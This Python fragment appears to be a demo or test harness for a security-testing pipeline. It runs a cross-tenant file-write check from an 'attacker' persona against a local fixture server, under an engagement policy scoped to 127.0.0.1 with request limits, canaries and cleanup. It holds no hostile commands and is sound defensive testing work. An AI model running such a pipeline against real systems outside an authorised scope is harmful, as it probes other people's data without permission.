    output.chmod(0o700)
    run_dir = output / schema
    run_dir.mkdir(mode=0o700, exist_ok=False)
    run_dir.chmod(0o700)
    migrate(dsn, schema)
    key_path = run_dir / "artifact-key.bin"
    key = os.urandom(32)
    _write_private(key_path, key)
    artifacts = SecureArtifactStore(run_dir / "artifacts", key=key)
    with start_file_test_server() as target:
        engagement_id = str(uuid4())
        policy = EngagementPolicy(
            engagement_id=engagement_id,
            allowed_origins=(target.base_url,),
            allowed_personas=("alice", "bob", "unauthenticated", "fixture-controller"),
            allowed_actions=("authenticate", "read", "upload", "cleanup"),
            allowed_ip_networks=("127.0.0.1/32",),
            max_requests=35, max_concurrency=1, allow_mutations=True,
        )
        plan = FileWritePlan(
            base_url=target.base_url,
            attacker_password=target.credentials.alice_password,
            owner_password=target.credentials.bob_password,
            cleanup_token=("invalid-fixture-token" if invalid_cleanup_token
                           else target.state.cleanup_token),
            expected_attacker_marker=target.state.alice_marker,
            expected_owner_marker=target.state.bob_marker,
            hunter_canary=f"audit-canary-hunter-{secrets.token_hex(16)}".encode(),
            candidate_route=candidate_route,
        )
        store = PostgresStore(dsn, engagement_id, schema, artifact_reader=artifacts.get)
        pipeline = asyncio.run(run_local_file_pipeline(
            store, policy, plan, artifacts,
            report_path=run_dir / "report.md",
            expected_verifier_canary=expected_verifier_canary,
        ))
        final = target.state.files[("tenant-b", "marker.txt")]
    return LocalFileDemoResult(
        schema, engagement_id, run_dir, key_path, pipeline, final,
        plan.expected_owner_marker,
    )
